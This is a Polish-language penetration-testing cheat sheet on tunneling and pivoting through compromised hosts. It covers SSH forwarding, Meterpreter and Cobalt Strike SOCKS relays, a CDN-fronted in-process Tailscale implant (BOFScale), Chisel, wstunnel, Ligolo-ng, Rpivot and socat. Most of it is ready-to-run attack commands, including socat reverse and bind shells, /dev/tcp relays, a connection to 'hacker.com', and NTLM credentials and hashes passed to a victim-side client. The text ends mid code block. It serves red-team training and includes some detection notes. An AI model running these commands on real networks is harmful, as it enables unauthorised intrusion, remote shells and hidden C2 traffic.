# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tunelowanie i przekierowywanie portów

{{#include ../banners/hacktricks-training.md}}

Aby udostępnić lokalną usługę HTTP lub TCP za pośrednictwem publicznego przekaźnika, zobacz [udostępnianie usług lokalnych w internecie](expose-local-to-the-internet.md). Ten rozdział omawia przekierowywanie i przeskakiwanie między hostami.

## <span class="translation-source-anchor" id="nmap-tip"></span>Wskazówka dotycząca Nmapa

> [!WARNING]
> Obsługa serwerów proxy w Nmapie jest ograniczona do połączeń TCP i nie wpływa na skanowanie pingiem, portów ani wykrywanie systemu operacyjnego. Gdy skaner znajduje się za serwerem proxy SOCKS, **wyłącz wykrywanie hostów** (`-Pn`) i użyj **skanowania przez nawiązanie połączenia TCP** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Host -> Skok -> InternalA -> InternalB**

Ostatnie polecenie używa opcji Evil-WinRM `-u` i `-i`, aby określić konto i host WinRM; domyślny port WinRM to 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH może przekazywać połączenia X11, dowolne porty TCP i gniazda domenowe Unix przez szyfrowany kanał.<sup>[[6]](#references)</sup>

Połączenie graficzne SSH (X)

Opcja `-Y` włącza zaufane przekazywanie X11, a `-C` żąda kompresji przekazywanych danych.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Zdalne Port2Port

Otwórz nowy port na serwerze SSH --> inny port

Przekierowanie zdalne (`-R`) nasłuchuje na serwerze SSH i łączy się ze stroną lokalną; jawny adres wiązania określa, które interfejsy mogą uzyskać dostęp do tego nasłuchującego portu.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Port lokalny --> zaatakowany host (SSH) --> Third_box:Port

Przekierowanie lokalne (`-L`) nasłuchuje na kliencie i łączy się z miejscem docelowym od strony serwera SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Port do sieci hosta (proxychains)

Port lokalny --> zaatakowany host (SSH) --> dowolne miejsce

Przekierowanie dynamiczne (`-D`) tworzy lokalny nasłuchujący serwer SOCKS4/SOCKS5, którego połączenia są nawiązywane ze strony zdalnej.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Wiele przeskoków za pomocą ProxyJump

Opcja `-J`/`ProxyJump` łączy się z hostem docelowym przez jeden lub więcej hostów pośredniczących, rozdzielonych przecinkami. Opcje przekierowania nadal dotyczą końcowego połączenia SSH, więc poniższy nasłuchujący serwer SOCKS otwiera połączenia do miejsc docelowych z hosta `internal-target`, a nie z pierwszego bastionu. Pozwala to uniknąć logowania się na host przesiadkowy i uruchamiania na nim drugiego klienta SSH.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Opcje specyficzne dla hostów przesiadkowych należy umieścić w `~/.ssh/config`; konfiguracja przekazywana w wierszu poleceń, przeznaczona dla hosta docelowego, nie jest automatycznie stosowana do hostów pośredniczących.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Zdalne przekierowanie portów

Przydaje się to do uzyskiwania odwrotnych powłok z hostów wewnętrznych przez DMZ na Twoim hoście:

Ustawienie serwera `GatewayPorts` określa, czy zdalne przekierowanie może nasłuchiwać poza interfejsem loopback; domyślnie ma wartość `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>Tunel VPN

Ten przykład oparty na koncie root tworzy urządzenia tunelowe na obu hostach. Serwer musi zezwalać na przekazywanie tun, a wybrane konto musi mieć dostęp do urządzenia tun; użycie konta `root` można tu umożliwić za pomocą ustawienia `PermitRootLogin yes`.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Włącz przekazywanie po stronie serwera

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Ustaw nową trasę po stronie klienta

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Zabezpieczenia – atak Terrapin (CVE-2023-48795)**  
> OpenSSH 9.6 dodał rozszerzenie strict-KEX, aby przeciwdziałać atakowi Terrapin na integralność we wczesnej fazie transportu. W miarę możliwości zaktualizuj obie strony, a w przypadku starszych implementacji postępuj zgodnie z zaleceniami dostawcy, zamiast zakładać, że przekazywany kanał jest chroniony samym numerem wersji.<sup>[[8]](#references)</sup>

## SSHUTTLE

Możesz **tunelować** cały **ruch** do **podsieci** przez host za pomocą **ssh** .\
Na przykład cały ruch kierowany do 10.10.10.0/24

`sshuttle` zapewnia przezroczyste proxy za pośrednictwem SSH i umożliwia wybór podsieci oraz niestandardowego polecenia SSH, jak pokazano poniżej.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Połącz się przy użyciu klucza prywatnego

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Polecenie `portfwd` w Metasploit obsługuje przekierowanie lokalne i zdalne, natomiast moduł proxy SOCKS jest przeznaczony do współpracy z trasami sesji lub `autoroute` i w tych przykładach domyślnie nasłuchuje na porcie 1080.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Port lokalny --> Zhakowany host (aktywna sesja) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Inny sposób:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Beacon w Cobalt Strike może przekazywać połączenia SOCKS4a/SOCKS5 przez Beacon; `rportfwd` nasłuchuje na zhakowanym hoście, natomiast `rportfwd_local` inicjuje połączenie z hostem docelowym z klienta Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Serwer proxy SOCKS

Otwórz port na serwerze Team Server na interfejsach, które mają kierować ruch przez Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> W tym przypadku **port jest otwierany na hoście Beacon**, a nie na serwerze Team Server, a ruch jest wysyłany do serwera Team Server, a stamtąd do wskazanego hosta:portu.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Instrukcja dotycząca przekierowania portów wstecznego podaje następujące informacje:<sup>[[14]](#references)</sup>

- Przekierowanie portów wstecznych Beacon służy do **tunelowania ruchu do serwera Team Server, a nie do przekazywania go między poszczególnymi maszynami**.
- Ruch jest **tunelowany w ramach ruchu C2 Beacon**, w tym przez łącza P2P.
- Wysokie numery portów zwykle pozwalają uniknąć ograniczeń dotyczących portów uprzywilejowanych, ale nadal obowiązują zasady systemu docelowego i ograniczenia wynikające z działających już nasłuchujących usług.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port lokalny

> [!WARNING]
> W tym przypadku **port jest otwierany na hoście Beacon**, a nie na serwerze Team Server, a **ruch jest wysyłany do klienta Cobalt Strike** (nie do serwera Team Server), a stamtąd do wskazanego hosta:portu.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Nakładkowa sieć Yggdrasil w przestrzeni użytkownika za pomocą yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) łączy się z szyfrowaną siecią IPv6 Yggdrasil bez interfejsu TUN ani uprawnień administratora. Udostępnia lokalny nasłuchujący serwer SOCKS5 do połączeń z nakładką oraz przekazywanie TCP w obu kierunkach.<sup>[[64]](#references)</sup> Węzeł przesiadkowy musi mieć możliwość połączenia się ze skonfigurowanym węzłem równorzędnym, a punkt końcowy operatora również musi dołączyć do sieci, aby uzyskać dostęp do swojego adresu nakładkowego.<sup>[[65]](#references)</sup>

Wygeneruj konfigurację i dodaj osiągalny URI węzła równorzędnego do sekcji `Peers`, a następnie wybierz nasłuchujący serwer SOCKS lub tryb udostępniania portu zdalnego.<sup>[[64]](#references)[[65]](#references)</sup> Ten drugi udostępnia usługę powiązaną z adresem `127.0.0.1:8080` na porcie `18080` adresu Yggdrasil węzła, a nie w zwykłym Internecie. W publicznej sieci nakładkowej inne węzły mogą uzyskać dostęp do udostępnionej usługi, więc połączenie z węzłem równorzędnym nie stanowi granicy kontroli dostępu.<sup>[[64]](#references)[[66]](#references)</sup> Poniższe polecenia to alternatywne uruchomienia tego samego węzła.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Agent Go może osadzić stos sieciowy w przestrzeni użytkownika zamiast uruchamiać osobny proces `yggstack`. ESET opisał implementację, która przy każdym uruchomieniu generowała nową tożsamość Ed25519, zmieniając adres IPv6 w sieci nakładkowej, oraz ustawiało puste `NodeInfo` i `NodeInfoPrivacy`, aby ograniczyć ujawniane metadane węzła. Komunikowała się z punktem końcowym HTTPS wewnątrz sieci nakładkowej i mogła udostępniać lokalny nasłuchujący port TCP pod swoim adresem nakładkowym.<sup>[[64]](#references)[[67]](#references)</sup>

Sieć nakładkowa może ukrywać ostateczny cel przed zwykłym podglądem ruchu wychodzącego, ale nie ukrywa połączeń z węzłami równorzędnymi ani adresu IP źródła widocznego dla bezpośrednich węzłów równorzędnych. Yggdrasil nie zapewnia anonimowości.<sup>[[66]](#references)[[67]](#references)</sup> Zobacz [prywatność w sieci i anonimową łączność](../privacy/network-privacy-and-anonymous-connectivity.md), aby poznać różnicę między szyfrowanym transportem a anonimowością.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: przekazywanie TCP w przestrzeni użytkownika bez konta

Tailcat korzysta z płaszczyzny danych Tailscale opartej na WireGuard, traversalu NAT i DERP, ale nie z płaszczyzny sterowania Tailscale. Nie wymaga konta Tailscale ani uprawnień administratora, nie instaluje tras hosta ani nie zmienia DNS. W przeciwieństwie do [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) lub działającego w procesie [tailnetu BOFScale](#bofscale---cdn-fronted-in-process-tailnet) serwer udostępnia *adres tailcat* poza kanałem. Klient używa tego adresu, aby uzyskać dostęp do portu udostępnianego przez zdalny węzeł.<sup>[[62]](#references)</sup>

W przypadku usługi TCP nasłuchującej już na porcie `4444` zdalnego węzła uruchom tam `serve`, a następnie przekaż wydrukowany adres poleceniu `forward` na kliencie. Drugie polecenie domyślnie nasłuchuje na `127.0.0.1:18080`, więc lokalny proces obsługujący wyłącznie zwykłe gniazda TCP może łączyć się z tym portem loopback, podczas gdy Tailcat przenosi jego ruch do zdalnego portu `4444`.<sup>[[62]](#references)</sup> Numery portów nie są specyficzne dla Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Adres zawiera publiczny klucz WireGuard serwera oraz, domyślnie w bieżących wydaniach, klucz wstępny. Traktuj go jak dane uwierzytelniające: nieograniczony serwer akceptuje peera znającego ten adres. Adres efemeryczny przestaje działać po wyłączeniu serwera. Zapisany klucz `default` sprawia, że zwykłe polecenie `serve` używa ponownie stałego adresu przy kolejnych uruchomieniach, dlatego sprawdź komunikat startowy i ogranicz dostęp klientów za pomocą `serve --allow`, jeśli adres może zostać ujawniony.<sup>[[62]](#references)</sup>

Połączenia mogą korzystać z bezpośredniej ścieżki UDP lub przekaźnika DERP. Dzięki temu nie trzeba używać dedykowanej domeny C2, ale aktywność sieciowa nie znika.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale — tailnet działający w procesie, z ruchem kierowanym przez CDN

[BOFScale](https://github.com/NetSPI/BOFscale) uruchamia zmodyfikowaną nakładkę Tailscale wewnątrz implantu C2 systemu Windows, bez instalowania sterownika TUN ani usługi. Składa się z trzech komponentów: asynchronicznego BOF-PE `c-shared` `tailscaled` w CGo, niewielkiego BOF-PE w C++, który komunikuje się z lokalnym API, oraz asynchronicznego mostu TCP–SOCKS5 `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 i DERP zgodne z CDN

Tailscale zwykle używa własnościowych aktualizacji HTTP do obsługi kanału sterującego TS2021 opartego na Noise oraz przekaźnika DERP. BOFScale zachowuje te strumienie bajtów, ale przesyła je przez WebSockety RFC 6455, używając `Sec-WebSocket-Protocol: ts2021` lub `derp`, dzięki czemu źródło Headscale/DERP kontrolowane przez operatora może działać za CDN akceptującym wyłącznie standardowe aktualizacje WebSocket. Zmodyfikowany klient ponawia próbę połączenia TS2021 przez WebSockety po HTTP `500`, ponawia próbę DERP po HTTP `426` i sprawia, że klient WebSocket DERP respektuje konfigurację proxy hosta; BOF ustawia `TS_DEBUG_DERP_WS_CLIENT=1`, aby pominąć pierwszą próbę, o której wiadomo, że się nie powiedzie.<sup>[[53]](#references)[[54]](#references)</sup>

CDN i proxy źródła muszą zachowywać aktualizacje WebSocket dla `/ts2021` i `/derp`, przekazywać `/key` jako zwykłe żądanie HTTP oraz wyłączać wewnętrzne limity czasu odczytu/zapisu, ponieważ sesje przekaźnikowe mogą pozostawać otwarte bezterminowo. Dostarczona konfiguracja Headscale włącza `verify_clients`, publikuje wyłącznie osadzoną mapę DERP operatora i pozostawia `derp.urls` puste, aby zapobiec przełączeniu na przekaźniki obsługiwane przez Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Demon działający w procesie i sterowanie nazwanym potokiem

Jeśli nie ustawiono inaczej, punkt wejścia BOF uruchamia `tailscaled` z opcjami `-tun=userspace-networking`, `-state mem:` i `-no-logs-no-support`, a następnie tworzy potok o nazwie będącej UUID. Przekierowuje standardowe wyjście i błędy Go przez potok systemowy do API wyjściowego Beacon, dzięki czemu cały demon i środowisko uruchomieniowe Go pozostają w pamięci, ale stan ani logi nie są zapisywane w katalogu Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

Lekki klient odtwarza lokalne API Tailscale oparte na HTTP/1.0 za pośrednictwem tego potoku. Otwiera potok z użyciem `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`, ponieważ warstwa `safesocket` demona podszywa się pod klienta potoku, wysyła `Tailscale-Cap: 125` i mapuje lokalne API na `up`, `down`, `status`, reklamowanie tras i operacje zamykania.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Nie wyładowuj ręcznie mapowanego BOF-PE w Go po zażądaniu zamknięcia demona: gorutyny środowiska uruchomieniowego i garbage collectora mogą nadal wykonywać kod z pamięci, którą wyładowuje loader. Uruchom `tailscaled` w jednorazowym procesie i zakończ ten proces, aby przeprowadzić końcowe czyszczenie.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Przekazywanie ruchu pochodzącego z hosta przez SOCKS5 w przestrzeni użytkownika

Przychodzące połączenia tailnet i reklamowane trasy podsieci działają w stosie sieciowym przestrzeni użytkownika, ale zwykłe procesy na przejętym hoście nie mają trasy systemowej do nakładki. `socksportfwd` nasłuchuje więc na porcie TCP dostępnym od strony ofiary, negocjuje SOCKS5 `NO AUTH` z nasłuchującym demonem pod adresem `0.0.0.0:1080`, wysyła żądanie `CONNECT` do miejsca docelowego w tailnet i asynchronicznie przekazuje dane w obu kierunkach. Gdy celem jest nazwa MagicDNS, używa `ATYP_DOMAIN`, dzięki czemu `tailscaled` rozwiązuje tę nazwę bez ujawniania jej resolverowi Windows.<sup>[[53]](#references)[[54]](#references)</sup>

Poniżej przedstawiono minimalny przebieg działań operatora; zarówno węzeł operatora, jak i implant muszą korzystać z poprawionych plików binarnych, ponieważ standardowy Tailscale nie obsługuje tej konfiguracji z CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Lokalne przekierowanie może oddzielić pozorny punkt nasłuchu uwierzytelniania od narzędzia przekaźnikowego: skłonić maszynę do uwierzytelnienia się na powiązanym porcie przejętego hosta, przekierować ruch przez tailnet do `ntlmrelayx` i przekazać go dalej do AD CS, LDAP, HTTP, SMB lub innego zgodnego celu. Zobacz [Wymuszanie uwierzytelnienia NTLM przez WebDAV](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) oraz [Przekaźnik ESC8 do AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), aby zapoznać się z etapami właściwymi dla danej podatności; BOFScale służy wyłącznie jako transport.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Wykrywanie

Szukaj współwystępowania tych sygnałów, a nie pojedynczego słabego wskaźnika: środowiska uruchomieniowego Go w procesie, który zwykle nie korzysta z Go, potoku UUID z liberalnym SDDL `D:(A;;GA;;;WD)`, nieoczekiwanego nasłuchu SOCKS na `0.0.0.0:1080` oraz długotrwałych połączeń TLS WebSocket z adresami CDN. Przy inspekcji TLS zwracaj uwagę na `Sec-WebSocket-Protocol: derp` lub `ts2021`, jeśli procesem, który je obsługuje, nie jest autoryzowana usługa `tailscaled`. Reguły `bofscale.yar` w repozytorium zawierają sygnatury pamięciowe dla wszystkich trzech komponentów BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Projekt udostępnia punkty końcowe tunelu, takie jak `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` i `tunnel.php`; przed uruchomieniem lokalnego serwera proxy prześlij jeden z obsługiwanych punktów końcowych.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Możesz pobrać go ze strony wydań [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel przesyła ruch TCP/UDP przez HTTP, korzystając z połączenia chronionego przez SSH; używaj zgodnych kompilacji klienta i serwera oraz sprawdź składnię poleceń dla wybranego wydania.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>gniazda

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Przekierowywanie portów

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) obsługuje statyczne lub dynamiczne przekierowania przez WebSocket, HTTP/2 lub WebTransport (HTTP/3 przez QUIC). Obecne kompilacje obsługują TCP, UDP, gniazda Unix, stdio, SOCKS5, proxy HTTP oraz nasłuchujące mechanizmy przezroczystego proxy w systemie Linux w trybie przekazywania i odwrotnym.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Odwrotny pivot SOCKS5

Uruchom serwer na maszynie atakującego i spraw, by pivot łączył się na zewnątrz za pomocą `-R`. W tym kierunku nasłuchujący SOCKS5 jest tworzony na **serwerze** , a żądane połączenia pochodzą z sieci **klienta/pivota** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Odwrotne przekazywanie statyczne działa w tym samym kierunku. Na przykład poniższe polecenie udostępnia `10.10.10.20:445`, dostępny z poziomu pivota, na porcie `8445` interfejsu loopback maszyny atakującego:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Szczegóły ruchu wychodzącego i transportu

- Dodaj `-p http://user:pass@proxy:8080` do klienta, aby połączyć się przez jawne proxy HTTP. W klientach takich jak `curl` użyj `socks5h://127.0.0.1:1080` (lub włącz w aplikacji obsługę DNS przez proxy), aby nazwy wewnętrzne były rozwiązywane po drugiej stronie tunelu, a nie ujawniane lokalnemu resolverowi.<sup>[[52]](#references)</sup>
- `wss://` wybiera WebSocket chroniony przez TLS. Klient `https://` wybiera HTTP/2, ale buforowanie lub konwersja do HTTP/1 przez odwrotne proxy/CDN często przerywa dwukierunkowy strumień; podczas testowania tego trybu udostępnij serwer wstunnel bezpośrednio.<sup>[[52]](#references)</sup>
- `wts://` wybiera WebTransport przez QUIC. Uruchom serwer z opcją `--enable-webtransport` (lub adresem nasłuchu `wts://`) i zezwól na UDP na porcie nasłuchu. Ten tryb nie może przechodzić przez standardowe proxy HTTP `CONNECT`, ponieważ takie proxy obsługuje TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Projekt nadrzędny ostrzega, by nie traktować osadzonego certyfikatu z podpisem własnym jako ochrony prywatności. Wybierz własny, prawidłowy certyfikat wraz z opcją `--tls-verify-certificate` (lub mTLS), nasłuchuj na proxy na interfejsie loopback, chyba że zdalny dostęp jest zamierzony, i tuneluj już zabezpieczone protokoły, gdy poufność ma znaczenie.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Skrócona instrukcja Ligolo-ng opisuje interfejs TUN na serwerze proxy, weryfikację odcisku palca certyfikatu agenta oraz konfigurację tras do tunelowanej sieci.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tunelowanie

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Powiązanie agenta i nasłuchiwanie

Ligolo-ng umożliwia dodawanie na agencie nasłuchujących portów przekazujących ruch na adres po stronie proxy, a jego zarezerwowany zakres `240.0.0.0/4` można trasować, aby uzyskać dostęp do lokalnych usług agenta.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Dostęp do lokalnych portów agenta

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot uruchamia tunel odwrotny z maszyny ofiary i udostępnia proxy SOCKS4 na adresie loopback maszyny atakującego; plik README opisuje również poświadczenia proxy NTLM oraz opcje obsługi skrótów.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivot przez **proxy NTLM**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat łączy typy adresów, takie jak `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` i `PROXY`; poniższe przykłady łączą opisane punkty końcowe.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Powłoka wiążąca

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Powłoka zwrotna

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port przez socks

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter przez SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
